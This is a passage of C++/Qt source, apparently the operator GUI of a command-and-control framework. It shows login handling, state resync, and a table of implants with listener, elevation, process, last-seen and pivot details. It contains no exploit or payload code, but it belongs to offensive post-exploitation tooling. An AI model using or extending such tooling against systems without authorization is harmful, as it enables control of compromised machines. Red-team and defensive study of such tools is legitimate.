    QTabWidget *tabs = bottom ? m_bottomTabs : m_rightTabs;
    const QList<QWidget *> &order = bottom ? m_bottomTabOrder : m_tabOrder;
    QWidget *page = tabs->widget(index);
    if (!page) {
        return nullptr;
    }
    const QString title = tabs->tabText(index);
    const QString tip = tabs->tabToolTip(index);
    // removeTab drops the tab but leaves the page alive (hidden inside the
    // widget's internal stack); re-parenting it out detaches it fully. The
    // × button is parked (unhooked, hidden) first so removeTab doesn't
    // delete it, and carried into the re-dock callback.
    auto *button = parkTabCloseButton(tabs, index);
    tabs->removeTab(index);
    page->setParent(nullptr);
    updateTabToggles(); // floating = unchecked in the View menu
    return spawnDetachedWindow(page, title, [this, page, title, tip, button,
                                             tabs, order]() {
        int target = 0;
        for (QWidget *prior : order) {
            if (prior == page) {
                break;
            }
            if (tabs->indexOf(prior) >= 0) {
                ++target;
            }
        }
        tabs->insertTab(target, page, title);
        tabs->setTabToolTip(target, tip);
        tabs->tabBar()->setTabButton(target, QTabBar::RightSide,
                                     button); // the page's own ×
        tabs->setCurrentIndex(target);
        updateTabToggles(); // re-docked = checked again
    });
}

// ---------------------------------------------------------------- connection

void MainWindow::applyLogin(const QUrl &url, const QString &username,
                            const QString &apiKey)
{
    // The FULL normalized origin (scheme + host + port + path prefix) is
    // kept — the old code retained only host()/port() and rebuilt every
    // later REST/WS URL as plaintext http/ws, silently downgrading an
    // https login (audit §1.1).
    const QUrl previousBase = m_baseUrl;
    m_baseUrl = url;
    m_username = username;
    m_apiToken = apiKey;
    // Logging into a DIFFERENT server must not mix the previous
    // server's cached state with the new one (audit §1.4): every list
    // cache, per-agent scrap, console buffer and the rehydration set is
    // cleared. Same-origin reconnects keep their caches.
    if (previousBase.isValid() && previousBase != url) {
        resetSessionState();
    }
    updateConnLabel();
    updateStatusMessageLayout();
    connectToServer();
}

// Recolours the status-bar connection label: green while the event hub
// is connected, red once it drops. The QSS colours key off the dynamic
// "connected" property, so the label is re-polished on every change to
// make the selector re-evaluate. The TEXT also carries the last REST
// health: the label used to reflect only the WebSocket, so it stayed
// green while REST was unauthorized or unavailable (audit §6.9).
void MainWindow::updateConnectionState(bool connected)
{
    // The label's colour rides the hub's live state; the text (which
    // also carries the REST health) is rebuilt in one place.
    m_hubConnectedFlag = connected;
    updateConnLabel();
}

void MainWindow::updateConnLabel()
{
    if (!m_connLabel) {
        return;
    }
    const bool connected = m_hubConnectedFlag;
    m_connLabel->setProperty("connected", connected);
    m_connLabel->style()->unpolish(m_connLabel);
    m_connLabel->style()->polish(m_connLabel);
    QString text;
    if (!m_baseUrl.isEmpty()) {
        text = QStringLiteral("%1 - %2")
                   .arg(m_username, serverurl::displayHostPort(m_baseUrl));
    } else {
        text = QStringLiteral("disconnected");
    }
    if (m_restError) {
        text += QStringLiteral(" (REST error)");
    }
    if (m_connLabel->text() != text) {
        m_connLabel->setText(text);
    }
    m_connLabel->setToolTip(
        QStringLiteral("Server connection\n%1\n"
                       "green: event hub connected · red: disconnected "
                       "(the WebSocket reconnects automatically)\n"
                       "%2")
            .arg(text,
                 m_restError
                     ? QStringLiteral("the last REST call failed — the "
                                       "hub may be up while the API is "
                                       "unauthorized")
                     : QString()));
    m_connLabel->update();
    updateStatusMessageLayout();
}

void MainWindow::connectToServer()
{
    // The login dialog validated the URL/port and handed out the key;
    // an empty origin/token just means nobody has logged in yet. The one
    // pre-login guard: standard guard tier (uicommon.h policy), its own
    // "log in first" wording rather than the guards' "connect first".
    if (m_baseUrl.isEmpty() || m_apiToken.isEmpty()) {
        showStatusMessage(QStringLiteral("log in first"), kStatusGuardMs);
        return;
    }

    // The FULL origin goes to both clients (scheme included — an https
    // login stays https/wss for every later call, audit §1.1). ApiClient
    // bumps its endpoint generation, so replies still in flight from a
    // previous server are dropped when they land.
    m_api.setEndpoint(m_baseUrl, m_apiToken);
    m_ws.start(m_baseUrl, m_apiToken);
    appendConsole(QStringLiteral("connecting to %1").arg(
        serverurl::displayHostPort(m_baseUrl)));
    refreshAgents();
    refreshListeners();
    refreshPayloads();
    refreshBofs();
    refreshDotnets();
    refreshLoaders();
    // Bind-address list for the bind dropdowns (the dialogs fall back to
    // the static pair until it lands).
    refreshBindAddresses();
    // Payload hosting settings (the Payloads tab's status label + the
    // context menu's URL copy build from them).
    m_api.fetchHosting();
    // Seed the Event log tab with the server's persisted audit history
    // (logins, task completions); live events stream in over the hub.
    // The buffer is cleared first and live events queue behind the
    // fetch, so a manual reconnect (File → Connect) re-seeds instead of
    // appending a second copy of the same history (audit §1.4).
    m_eventLog.clear();
    m_eventKeys.clear();
    m_eventLogTable->setRowCount(0);
    m_seededLiveEvents.clear();
    m_seedingEvents = true;
    m_api.listEvents(QString(), 200);
}

// Reconnect reconciliation (audit §1.4): the hub has no replay cursor,
// so every current-state resource the missed events could have changed
// is re-fetched, and the audit history is re-seeded (dedup against the
// buffered rows keeps the live entries that arrived during the fetch
// window from doubling).
void MainWindow::resyncAfterReconnect()
{
    appendConsole(QStringLiteral("event hub reconnected — resyncing state"));
    refreshAgents();
    refreshListeners();
    refreshPayloads();
    refreshBofs();
    refreshDotnets();
    refreshLoaders();
    refreshBindAddresses();
    m_api.fetchHosting();
    if (!m_selectedAgentId.isEmpty()) {
        m_api.getAgent(m_selectedAgentId);
        m_api.listAgentTasks(m_selectedAgentId, 100);
        m_api.listScreenshots(m_selectedAgentId);
        m_api.listDownloads(m_selectedAgentId);
    }
    // History re-seed: clear + refetch, with the dedup keys keeping any
    // row that was buffered AND appears in the history from doubling.
    m_eventLog.clear();
    m_eventKeys.clear();
    m_eventLogTable->setRowCount(0);
    m_seededLiveEvents.clear();
    m_seedingEvents = true;
    m_api.listEvents(QString(), 200);
}

// Fresh-session state for a login against a different server origin
// (audit §1.4): nothing from the previous server may leak into the new
// session's views.
void MainWindow::resetSessionState()
{
    m_agents = QJsonArray{};
    m_listeners = QJsonArray{};
    m_payloads = QJsonArray{};
    m_bofs = QJsonArray{};
    m_dotnets = QJsonArray{};
    m_bindAddresses.clear();
    m_selectedListenerId.clear();
    m_rehydrated.clear();
    m_agentLogs.clear();
    m_generalLog.clear();
    m_agentCwd.clear();
    m_commandCwd.clear();
    m_selectedAgentId.clear();
    m_selectedAgentName.clear();
    m_selectedAgentJson = QJsonObject{};
    m_consoleDispatches.clear();
    m_commandHistory.clear();
    m_historyPos = -1;
    m_hosting = QJsonObject{};
    m_restError = false;
    m_eventLog.clear();
    m_eventKeys.clear();
    m_seededLiveEvents.clear();
    m_lastRows.clear();
    updateStatusCounts();
    populateAgentsTable(m_agents);
    populateListenersTable(m_listeners);
    populatePayloadsTable(m_payloads);
    populateArtifactTable(m_bofsTable, m_bofs);
    populateArtifactTable(m_dotnetsTable, m_dotnets, true);
    m_graphView->setAgents(m_agents);
    m_graphView->setListeners(m_listeners);
    m_graphView->setSelectedAgent(QString());
    for (const QString &agentId : m_filesBrowser->cachedAgents()) {
        m_filesBrowser->dropAgent(agentId);
    }
    for (const QString &agentId : m_processTree->cachedAgents()) {
        m_processTree->dropAgent(agentId);
    }
    for (const QString &agentId : m_screenshotsViewer->cachedAgents()) {
        m_screenshotsViewer->dropAgent(agentId);
    }
    for (const QString &agentId : m_downloadsViewer->cachedAgents()) {
        m_downloadsViewer->dropAgent(agentId);
    }
    populateTasksTable({});
    m_commandBar->setVisible(false);
    renderConsole();
    updateHostingStatusLabel();
}

// ------------------------------------------------------------------- agents

void MainWindow::refreshAgents()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listAgents();
}

void MainWindow::scheduleAgentRefresh()
{
    m_agentRefreshTimer.start();
}

void MainWindow::scheduleTaskRefresh()
{
    m_taskRefreshTimer.start();
}

void MainWindow::schedulePayloadRefresh()
{
    m_payloadRefreshTimer.start();
}

void MainWindow::scheduleBofRefresh()
{
    m_bofRefreshTimer.start();
}

void MainWindow::scheduleDotnetRefresh()
{
    m_dotnetRefreshTimer.start();
}

// "Last seen" column text: how long ago an implant checked in, as a
// compact counter ("12s", "3m 42s", "5h 12m", "2d 3h"). updateAgents-
// SeenAges() recomputes it every second; the adjacent "Last seen date"
// column carries the absolute timestamp.
static QString formatSeenAge(const QDateTime &seenUtc, const QDateTime &nowUtc)
{
    const qint64 secs = qMax<qint64>(0, seenUtc.msecsTo(nowUtc) / 1000);
    if (secs < 60) {
        return QStringLiteral("%1s").arg(secs);
    }
    if (secs < 3600) {
        return QStringLiteral("%1m %2s").arg(secs / 60).arg(secs % 60);
    }
    if (secs < 86400) {
        return QStringLiteral("%1h %2m").arg(secs / 3600).arg((secs % 3600) / 60);
    }
    return QStringLiteral("%1d %2h").arg(secs / 86400).arg((secs % 86400) / 3600);
}

// Row wash for elevated implants: the theme's neon pink (#ff71ce)
// diluted to ~18% over the table base (#101021) — same hue as the
// accents elsewhere, muted enough for a whole-row background.
static const QColor kElevatedRowTint(0x3b, 0x21, 0x40);

void MainWindow::populateAgentsTable(const QJsonArray &agents)
{
    // id -> name for the Listener column (same cached listener rows the
    // generate dialog reads). The server nulls agents.listener_id when its
    // listener is deleted, so a null here means "no channel attributed";
    // a stale cache falls back to the raw id (mirrors the Payloads tab).
    QHash<QString, QString> listenerNames;
    for (const QJsonValue &value : m_listeners) {
        const QJsonObject listener = value.toObject();
        listenerNames.insert(listener.value(QStringLiteral("id")).toString(),
                             listener.value(QStringLiteral("name")).toString());
    }

    // id -> display label for the Via column (pivot parent attribution):
    // the parent's hostname, falling back to its name when the record has
    // not been initialized yet. Built over the WHOLE list first so a
    // parent row that arrives after its child still resolves.
    QHash<QString, QString> agentLabels;
    for (const QJsonValue &value : agents) {
        const QJsonObject agent = value.toObject();
        const QString hostname = agent.value(QStringLiteral("hostname")).toString();
        agentLabels.insert(agent.value(QStringLiteral("id")).toString(),
                          hostname.isEmpty()
                              ? agent.value(QStringLiteral("name")).toString()
                              : hostname);
    }

    m_agentsTable->setSortingEnabled(false);
    m_agentsTable->blockSignals(true);
    m_agentsTable->setRowCount(static_cast<int>(agents.size()));

    int row = 0;
    for (const QJsonValue &value : agents) {
        const QJsonObject agent = value.toObject();
        const QString id = agent.value(QStringLiteral("id")).toString();

        // Elevated context: os_info.integrity is the integrity level of
        // the implant's process token, re-collected at startup and by
        // sysinfo tasks. High/System counts as elevated — the same
        // definition as the graph's privileged shield badge
        // (graphview.cpp). Absent until the agent first checks in.
        const QJsonObject osInfo = agent.value(QStringLiteral("os_info")).toObject();
        const QString integrity =
            osInfo.value(QStringLiteral("integrity")).toString();
        const bool elevated =
            integrity.compare(QLatin1String("High"), Qt::CaseInsensitive) == 0 ||
            integrity.compare(QLatin1String("System"), Qt::CaseInsensitive) == 0;

        auto *idItem = new QTableWidgetItem(id);
        idItem->setData(Qt::UserRole, id);
        // The little computer badge in the left-most column: standard
        // beacon, or the privileged variant with its lightning bolt.
        idItem->setIcon(QIcon(elevated
                                  ? QStringLiteral(":/assets/beacon_computer_privileged.svg")
                                  : QStringLiteral(":/assets/beacon_computer.svg")));
        m_agentsTable->setItem(row, 0, idItem);
        m_agentsTable->setItem(row, 1,
                               new QTableWidgetItem(agent.value(QStringLiteral("name")).toString()));
        m_agentsTable->setItem(row, 2,
                               new QTableWidgetItem(agent.value(QStringLiteral("status")).toString()));
        m_agentsTable->setItem(row, 3,
                               new QTableWidgetItem(agent.value(QStringLiteral("hostname")).toString()));
        m_agentsTable->setItem(row, 4,
                               new QTableWidgetItem(agent.value(QStringLiteral("username")).toString()));
        auto *elevatedItem = new QTableWidgetItem(
            elevated ? QStringLiteral("yes") : QStringLiteral("-"));
        elevatedItem->setToolTip(
            integrity.isEmpty() || integrity == QLatin1String("-")
                ? QStringLiteral("integrity not reported — the implant has "
                                 "not checked in yet")
                : QStringLiteral("token integrity of the implant's process: %1%2")
                      .arg(integrity,
                           elevated ? QStringLiteral(" (privileged)")
                                    : QString()));
        m_agentsTable->setItem(row, 5, elevatedItem);
        m_agentsTable->setItem(row, 6,
                               new QTableWidgetItem(agent.value(QStringLiteral("ip")).toString()));
        // The listener this implant beacons to. Null = no channel
        // attributed (never bound, or its listener was deleted); an id
        // missing from the cache shows raw until the next listener refresh.
        const QJsonValue listenerId = agent.value(QStringLiteral("listener_id"));
        const QString listenerIdStr =
            listenerId.isNull() || listenerId.isUndefined()
                ? QString()
                : listenerId.toString();
        m_agentsTable->setItem(
            row, 7,
            new QTableWidgetItem(listenerIdStr.isEmpty()
                                     ? QStringLiteral("-")
                                     : listenerNames.value(listenerIdStr,
                                                           listenerIdStr)));
        // The process the implant runs inside of. Exe implants report
        // themselves; manual-map (bin) payloads report the host loader
        // (e.g. rundll32.exe). Comes from the os_info blob attached to
        // every check-in; absent until the agent first checks in.
        const QString exePath = osInfo.value(QStringLiteral("exe")).toString();
        QString procName;
        if (!exePath.isEmpty()) {
            const int slash = exePath.lastIndexOf(QLatin1Char('\\'));
            procName = slash >= 0 ? exePath.mid(slash + 1) : exePath;
        }
        auto *procItem = new QTableWidgetItem(procName.isEmpty() ? QStringLiteral("-")
                                                                 : procName);
        if (!exePath.isEmpty()) {
            procItem->setToolTip(exePath);
        }
        m_agentsTable->setItem(row, 8, procItem);
        // The implant's process id, from the same os_info blob. "-"
        // until the agent first checks in. The numeric value rides
        // Qt::UserRole+1 so header sorting can compare numbers instead
        // of display text (audit §7.4).
        const QJsonValue pidVal = osInfo.value(QStringLiteral("pid"));
        auto *pidItem = new QTableWidgetItem(
            pidVal.isDouble() ? QString::number(pidVal.toInteger())
                              : QStringLiteral("-"));
        if (pidVal.isDouble()) {
            pidItem->setData(Qt::UserRole + 1, pidVal.toInteger());
        }
        m_agentsTable->setItem(row, 9, pidItem);
        // NULL last_seen means provisioned but never checked in yet. The
        // counter column shows the live age; the timestamp rides along in
        // the item so updateAgentsSeenAges() can recompute it every
        // second without another server round trip.
        const QJsonValue lastSeen = agent.value(QStringLiteral("last_seen"));
        const QDateTime seenUtc =
            lastSeen.isNull() ? QDateTime()
                              : QDateTime::fromString(lastSeen.toString(),
                                                      Qt::ISODate);
        auto *seenItem = new QTableWidgetItem(
            seenUtc.isValid()
                ? formatSeenAge(seenUtc, QDateTime::currentDateTimeUtc())
                : QStringLiteral("(pending)"));
        if (seenUtc.isValid()) {
            seenItem->setData(Qt::UserRole, seenUtc);
            // Numeric sort key for the counter column (audit §7.4):
            // "10s" before "9s" is text ordering, not age ordering.
            seenItem->setData(Qt::UserRole + 1,
                              seenUtc.toMSecsSinceEpoch());
        }
        m_agentsTable->setItem(row, 10, seenItem);
        // The counter's absolute counterpart: when exactly the implant
        // was last seen, in the operator's local time.
        m_agentsTable->setItem(
            row, 11,
            new QTableWidgetItem(seenUtc.isValid()
                                     ? seenUtc.toLocalTime().toString(
                                           QStringLiteral("yyyy-MM-dd HH:mm:ss"))
                                     : QStringLiteral("-")));
        // Sleep / Pending: numeric sort keys ride Qt::UserRole+1 (the
        // display text is what QTableWidget would otherwise sort by —
        // "100" before "20", audit §7.4).
        const qint64 sleepSec = jsonId(agent.value(QStringLiteral("sleep")), 0);
        auto *sleepItem = new QTableWidgetItem(QString::number(sleepSec));
        sleepItem->setData(Qt::UserRole + 1, sleepSec);
        m_agentsTable->setItem(row, 12, sleepItem);
        const qint64 pendingCount =
            jsonId(agent.value(QStringLiteral("pending_tasks")), 0);
        auto *pendingItem = new QTableWidgetItem(QString::number(pendingCount));
        pendingItem->setData(Qt::UserRole + 1, pendingCount);
        m_agentsTable->setItem(row, 13, pendingItem);
        // Beacon->beacon pivot attribution: the parent whose listener
        // relayed this implant's first check-in. "-" = direct connection;
        // a stale cache (parent row not in this list) falls back to the
        // raw id, mirroring the Listener column.
        const QJsonValue parentId = agent.value(QStringLiteral("parent_agent_id"));
        const QString parentIdStr =
            parentId.isNull() || parentId.isUndefined() ? QString()
                                                        : parentId.toString();
        m_agentsTable->setItem(
            row, 14,
            new QTableWidgetItem(parentIdStr.isEmpty()
                                     ? QStringLiteral("-")
                                     : agentLabels.value(parentIdStr, parentIdStr)));
        // Elevated rows get the whole row washed in the muted pink —
        // the neon accent diluted onto the table base, so the tint
        // reads as "this one is special" without fighting the text.
        if (elevated) {
            for (int col = 0; col < m_agentsTable->columnCount(); ++col) {
                if (QTableWidgetItem *item = m_agentsTable->item(row, col)) {
                    item->setBackground(kElevatedRowTint);
                }
            }
        }
        row++;
    }

    m_agentsTable->blockSignals(false);
    m_agentsTable->setSortingEnabled(true);

    // Restore the selection across refreshes. The selected implant's
    // full record is looked up by id (the table's row order need not
    // match the feed's after a re-sort), so the detail cache (prompt
    // attribution, sleep/jitter prefill) is refreshed here too — an
    // agent_updated that arrives while the row is ALREADY selected
    // never fires currentCellChanged, and the old early-return left the
    // stale record in place (audit §3.2).
    if (!m_selectedAgentId.isEmpty()) {
        for (int r = 0; r < m_agentsTable->rowCount(); r++) {
            if (m_agentsTable->item(r, 0) &&
                m_agentsTable->item(r, 0)->data(Qt::UserRole).toString() == m_selectedAgentId) {
                m_agentsTable->setCurrentCell(r, 0);
                break;
            }
        }
        for (const QJsonValue &value : agents) {
            const QJsonObject agent = value.toObject();
            if (agent.value(QStringLiteral("id")).toString() == m_selectedAgentId) {
                m_selectedAgentJson = agent;
                updateCommandPrompt();
                break;
            }
        }
    }
}

void MainWindow::updateAgentsSeenAges()
{
    // Recompute the "Last seen" counters from the timestamps populate
    // stored in each row's item. The setText guard skips pointless
    // dataChanged events on ticks where nothing changed (pending rows).
    // When the counter column IS the sort column, Qt's re-sort-on-data-
    // change makes rows trade places as ages cross over — expected
    // behaviour when sorting by age; any other sort column is stable.
    const QDateTime now = QDateTime::currentDateTimeUtc();
    for (int r = 0; r < m_agentsTable->rowCount(); ++r) {
        QTableWidgetItem *item = m_agentsTable->item(r, 10);
        if (!item) {
            continue;
        }
        const QDateTime seen = item->data(Qt::UserRole).toDateTime();
        const QString text = seen.isValid() ? formatSeenAge(seen, now)
                                            : QStringLiteral("(pending)");
        if (item->text() != text) {
            item->setText(text);
        }
    }
    // The counter's TEXT changed, so a text sort is stale; re-apply the
    // numeric ordering when that column is the active one.
    if (m_agentsTable->horizontalHeader()->sortIndicatorSection() == 10 &&
        m_agentsTable->isSortingEnabled()) {
        resortAgentsColumn(10, m_agentsTable->horizontalHeader()
                                   ->sortIndicatorOrder());
    }
}

// Numeric re-sort of the agents table's display-string columns (audit
// §7.4): QTableWidget compares display TEXT, which orders "100" before
// "20" and "10s" before "9s". The populate pass stores the numeric
// value on Qt::UserRole+1; this pass re-orders the rows by it once
// Qt's text sort has landed (sortIndicatorChanged fires after). Rows
// without a numeric key (e.g. "(pending)") sort after every keyed row.
void MainWindow::resortAgentsColumn(int column, Qt::SortOrder order)
{
    const bool numeric = column == 9 || column == 10 || column == 12 ||
                         column == 13;
    if (!numeric || !m_agentsTable->isSortingEnabled()) {
        return;
    }
    const int rows = m_agentsTable->rowCount();
    if (rows < 2) {
        return;
    }
    // Gather each row's index, then re-insert the rows in numeric
    // order. The items move with their rows (takeItem/setItem), so no
    // per-cell data is rebuilt.
    QList<int> indices;
    indices.reserve(rows);
    for (int r = 0; r < rows; ++r) {
        indices.append(r);
    }
    const bool ascending = order == Qt::AscendingOrder;
    std::stable_sort(indices.begin(), indices.end(),
                     [this, column, ascending](int a, int b) {
                         const QTableWidgetItem *ia =
                             m_agentsTable->item(a, column);
                         const QTableWidgetItem *ib =
                             m_agentsTable->item(b, column);
                         const bool hasA =
                             ia && ia->data(Qt::UserRole + 1).canConvert<qint64>();
                         const bool hasB =
                             ib && ib->data(Qt::UserRole + 1).canConvert<qint64>();
                         if (hasA != hasB) {
                             return hasA; // keyed rows first, both orders
                         }
                         if (!hasA) {
                             return false;
                         }
                         const qint64 ka = ia->data(Qt::UserRole + 1).toLongLong();
                         const qint64 kb = ib->data(Qt::UserRole + 1).toLongLong();
                         return ascending ? ka < kb : ka > kb;
                     });
    m_agentsTable->setSortingEnabled(false);
    m_agentsTable->blockSignals(true);
    const int columns = m_agentsTable->columnCount();
    // Detach every row's items, then re-insert in the sorted order.
    QList<QList<QTableWidgetItem *>> detached;
    detached.reserve(rows);
    for (int r = 0; r < rows; ++r) {
        QList<QTableWidgetItem *> rowItems;
        rowItems.reserve(columns);
        for (int c = 0; c < columns; ++c) {
            rowItems.append(m_agentsTable->takeItem(r, c));
        }
        detached.append(rowItems);
    }
    for (int i = 0; i < indices.size(); ++i) {
        const QList<QTableWidgetItem *> &rowItems = detached.at(indices.at(i));
        for (int c = 0; c < columns; ++c) {
            if (rowItems.at(c)) {
                m_agentsTable->setItem(i, c, rowItems.at(c));
            }
        }
    }
    m_agentsTable->blockSignals(false);
    m_agentsTable->setSortingEnabled(true);
}

void MainWindow::showStatusMessage(const QString &message, int timeoutMs)
{
    m_statusMessageText = message;
    updateStatusMessageLayout();
    if (timeoutMs > 0) {
        m_statusClearTimer.start(timeoutMs);
    } else {
        m_statusClearTimer.stop();
    }
}

// Binds the transient status label for the shared policy guards
// (uicommon.h): requireConnection/requireSelection take the message +
// timeout as a callable, so the standard wording and tier live with the
// policy instead of at each call site.
ShowStatusMessage MainWindow::statusMessageSink()
{
    return [this](const QString &message, int timeoutMs) {
        showStatusMessage(message, timeoutMs);
    };
}

// The save confirmation (plan §3.1): the console line is the persistent
// record of where the file landed; the transient status is the standard
// "saved <path>" at the linger tier (kStatusErrorMs — the two save sites
// split between 5000 and 6000 before this unification). *consoleLine*
// names the saved artifact for the console ("saved <path>" for the
// Downloads-tab save, "payload saved to <path>" for the payload download).
// The event-log row is the record that survives a console clear and a
// selection switch (audit §6.9: with an implant selected, the general
// console the line went to is not on screen).
void MainWindow::notifySavedFile(const QString &path, const QString &consoleLine)
{
    appendConsole(consoleLine);
    recordClientEvent(QStringLiteral("file saved"), consoleLine);
    showStatusMessage(QStringLiteral("saved %1").arg(path), kStatusErrorMs);
}

// The hosting URL copy: the console keeps the full URL (its only
// persistent record), the transient status is the standard
// "hosting URL copied" notice.
void MainWindow::notifyHostingUrlCopied(const QString &url)
{
    appendConsole(QStringLiteral("hosting URL copied: %1").arg(url));
    showStatusMessage(QStringLiteral("hosting URL copied"), kStatusNoticeMs);
}

// The hosting bind failure: the console line names the endpoint and port
// the socket failed on; the transient status carries the server's error
// text at the linger tier (kStatusErrorMs).
void MainWindow::notifyHostingBindError(const QString &endpoint, int port,
                                        const QString &bindError)
{
    appendConsole(QStringLiteral("payload hosting bind error on %1:%2: %3")
                      .arg(endpoint)
                      .arg(port)
                      .arg(bindError));
    showStatusMessage(QStringLiteral("hosting bind error: %1").arg(bindError),
                      kStatusErrorMs);
}

void MainWindow::updateStatusMessageLayout()
{
    if (!m_statusMessage) {
        return;
    }
    // Left-anchored replacement for QStatusBar::showMessage: a plain
    // status-bar widget (see buildUi), so the fixed labels next to it are
    // never hidden behind it. The stretch factor keeps them pinned left
    // while this truncates.
    // QLabel's minimum width follows its text, so a long path in a
    // narrow window would bloat the whole status line: display an
    // elided middle-truncated form (keeps both ends legible) and put
    // the full text in the tooltip.
    const QString &message = m_statusMessageText;
    const QFontMetrics fm(m_statusMessage->font());
    const QLayout *layout = statusBar()->layout();
    int reservedWidth = layout->contentsMargins().left()
        + layout->contentsMargins().right();
    int fixedLabelCount = 0;
    const auto reserveLabel = [&reservedWidth, &fixedLabelCount](const QLabel *label) {
        // isHidden(), rather than isVisible(), also works before the main
        // window has been shown for the first time.
        if (label && !label->isHidden()) {
            reservedWidth += label->sizeHint().width();
            ++fixedLabelCount;
        }
    };
    reserveLabel(m_countsLabel);
    reserveLabel(m_connLabel);
    reserveLabel(m_hostingServerLabel);
    // Reserve the gaps between the fixed labels and the final gap before
    // the message label.
    reservedWidth += fixedLabelCount * layout->spacing();
    const int maxWidth = qMax(
        0, statusBar()->contentsRect().width() - reservedWidth);
    const QString display = fm.horizontalAdvance(message) > maxWidth
        ? fm.elidedText(message, Qt::ElideMiddle, maxWidth)
        : message;
    if (m_statusMessage->text() != display) {
        m_statusMessage->setText(display);
    }
    m_statusMessage->setToolTip(message.isEmpty() ? QString() : message);
}

void MainWindow::resizeEvent(QResizeEvent *event)
{
    QMainWindow::resizeEvent(event);
    updateStatusMessageLayout();
}

void MainWindow::updateStatusCounts()
{
    if (!m_countsLabel) {
        return;
    }
    const QString counts =
        QStringLiteral("Listeners: %1 | Agents: %2 | BOFs: %3 | .NET: %4 | Payloads: %5")
            .arg(m_listeners.size())
            .arg(m_agents.size())
            .arg(m_bofs.size())
            .arg(m_dotnets.size())
            .arg(m_payloads.size());
    // In-place update avoids the show/hide flashes caused by transient
    // status messages, and the guard skips repaints when nothing changed.
    if (m_countsLabel->text() != counts) {
        m_countsLabel->setText(counts);
        updateStatusMessageLayout();
    }
}

void MainWindow::onAgentsReceived(const QJsonArray &agents)
{
    m_restError = false; // a healthy REST round trip clears the label flag
    m_agents = agents; // cached so a later listener refresh can re-resolve
    updateStatusCounts();
    populateAgentsTable(agents);
    m_graphView->setAgents(agents);
}

void MainWindow::onAgentRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    QTableWidgetItem *item = m_agentsTable->item(row, 0);
    if (!item) {
        return;
    }
    const QString id = item->data(Qt::UserRole).toString();
    if (id == m_selectedAgentId) {
        return; // selection re-applied by a refresh; detail already loaded
        // (populateAgentsTable refreshes the cached record when the row
        // is re-selected, so an agent_updated never goes stale here)
    }
    m_selectedAgentId = id;
    // Selection-scoped detail state belongs to the PREVIOUS selection
    // until the new implant's detail lands: clear it up front so the
    // prompt's parent attribution and the sleep/jitter prefill never
    // show the old implant's values for the new one (audit §3.2).
    m_selectedAgentName.clear();
    m_selectedAgentJson = QJsonObject{};
    // The graph mirrors the table's selection (loop-free: the graph's
    // setSelectedAgent emits nothing back).
    m_graphView->setSelectedAgent(id);
    populateTasksTable({});
    // The bottom-pane viewers are per-agent: each swaps in the selected
    // implant's cached state (file tree, ps snapshot, screenshot gallery,
    // downloads list) instead of starting blank.
    m_filesBrowser->openAgent(id, QString(), /*autoOpen=*/false);
    m_processTree->setAgent(id, QString());
    // The screenshots gallery swaps in its cache; the refetch keeps it
    // fresh (captures that landed while the implant was off-screen).
    m_screenshotsViewer->setAgent(id, QString());
    m_api.listScreenshots(id);
    // Same for the downloads list (downloads that landed while the
    // implant was off-screen arrive with the refetch).
    m_downloadsViewer->setAgent(id, QString());
    m_api.listDownloads(id);
    // Cobalt Strike style: the command bar appears for the selected implant,
    // the console switches to that implant's own log, and the prompt picks
    // up that implant's working directory.
    m_commandCwd = m_agentCwd.value(id);
    updateCommandPrompt();
    m_commandBar->setVisible(true);
    renderConsole();
    m_commandEdit->setFocus();
    m_api.getAgent(id);
    // One-time session rehydration per run: the server keeps a persistent
    // session record for every implant (console transcript, ps snapshot,
    // directory listings, cwd — docs/protocol.md "Session state"); fetch
    // it the first time this implant is selected so a client restart (or
    // a switch away and back) restores the working view. The set entry
    // marks the ATTEMPT; a failed fetch removes it again (sessionFailed)
    // so the next selection retries instead of skipping recovery
    // forever (audit §3.1).
    if (!m_rehydrated.contains(id)) {
        m_rehydrated.insert(id);
        m_api.fetchAgentSession(id);
    }
}

QString MainWindow::selectedAgentId() const
{
    return m_selectedAgentId;
}

QString MainWindow::selectedTaskId() const
{
    if (m_tasksTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_tasksTable->item(m_tasksTable->currentRow(), 0);
    return item ? item->data(Qt::UserRole).toString() : QString();
}

void MainWindow::onAgentDetail(const QJsonObject &agent, const QJsonArray &recentTasks)
{
    if (agent.value(QStringLiteral("id")).toString() != m_selectedAgentId) {
        return; // stale response for a previous selection
    }
    // The identity fields (name/status/host/user/ip/sleep/pending) live in
    // the Agents tab rows; the detail fetch only feeds the command prompt
    // and the Jobs table here.
    m_selectedAgentName = agent.value(QStringLiteral("name")).toString();
    m_selectedAgentJson = agent; // sleep/jitter prefill for the quick actions
    m_filesBrowser->setAgentName(m_selectedAgentName);
    // Same-id setAgent calls only refresh the label — the cached tree,
    // ps snapshot, gallery and downloads list stay as they are.
    m_processTree->setAgent(m_selectedAgentId, m_selectedAgentName);
    m_screenshotsViewer->setAgent(m_selectedAgentId, m_selectedAgentName);
    m_downloadsViewer->setAgent(m_selectedAgentId, m_selectedAgentName);
    updateCommandPrompt();
    populateTasksTable(recentTasks);
}

void MainWindow::deleteAgent()
{
    const QString id = selectedAgentId();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("an agent"))) {
        return;
    }
    if (confirmDestructive(this, QStringLiteral("Delete agent"),
                           QStringLiteral("Delete agent %1 with its tasks and "
                                          "results?")
                               .arg(id))) {
        m_api.deleteAgent(id);
    }
}

// ---------------------------------------------------------------- listeners

void MainWindow::refreshListeners()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listListeners();
}

void MainWindow::scheduleListenerRefresh()
{
    m_listenerRefreshTimer.start();
}

// Bind-address list (GET /api/v1/bind-addresses): the source of truth for
// the ListenerDialog/HostingDialog bind dropdowns. Fetched with the other
// current-state lists (connect + resync); a failure rides the shared
// apiError presentation (transient status + event log — no modal for a
// routine fetch failure) and the dialogs keep their static fallback.
void MainWindow::refreshBindAddresses()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listBindAddresses();
}

void MainWindow::onBindAddressesReceived(const QJsonArray &addresses)
{
    // Trim and drop non-string/empty entries; the server's order is kept
    // (it is the source of truth, not a suggestion to re-sort).
    QStringList cleaned;
    for (const QJsonValue &value : addresses) {
        const QString address = value.toString().trimmed();
        if (!address.isEmpty() && !cleaned.contains(address)) {
            cleaned << address;
        }
    }
    m_bindAddresses = cleaned;
}

void MainWindow::onListenersReceived(const QJsonArray &listeners)
{
    m_listeners = listeners;
    updateStatusCounts();
    populateListenersTable(listeners);
